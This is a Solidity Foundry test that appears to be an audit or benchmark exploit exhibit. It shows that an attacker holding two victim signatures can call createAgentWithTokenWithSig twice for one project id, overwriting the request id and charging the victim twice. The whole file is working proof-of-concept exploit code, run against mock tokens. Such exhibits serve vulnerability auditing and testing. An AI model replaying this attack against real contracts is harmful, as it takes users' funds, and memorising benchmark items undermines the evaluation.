// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L04_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1 ether);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _attemptDuplicate(address attacker)
        private
        returns (bool secondOk, bytes32 req1, bytes32 req2)
    {
        bytes32 pid = keccak256("duplicate-project");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";

        bytes memory sig1 = _sign(pid, proposal, url1);
        bytes memory sig2 = _sign(pid, proposal, url2);

        vm.startPrank(attacker);
        req1 = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url1, address(mockToken), sig1
        );

        try blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url2, address(mockToken), sig2
        ) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();
    }

    function exploit() internal override {
        address victim = vm.addr(PK);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);

        _setupPayment();

        mockToken.mint(victim, 10 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        (bool secondOk, bytes32 req1, bytes32 req2) = _attemptDuplicate(attacker);

        assertTrue(secondOk, "second signed createAgentWithTokenWithSig did not succeed");
        assertEq(req1, req2, "second request did not overwrite first request id");
        assertEq(mockToken.balanceOf(victim), 8 ether, "victim did not pay twice");
    }
}
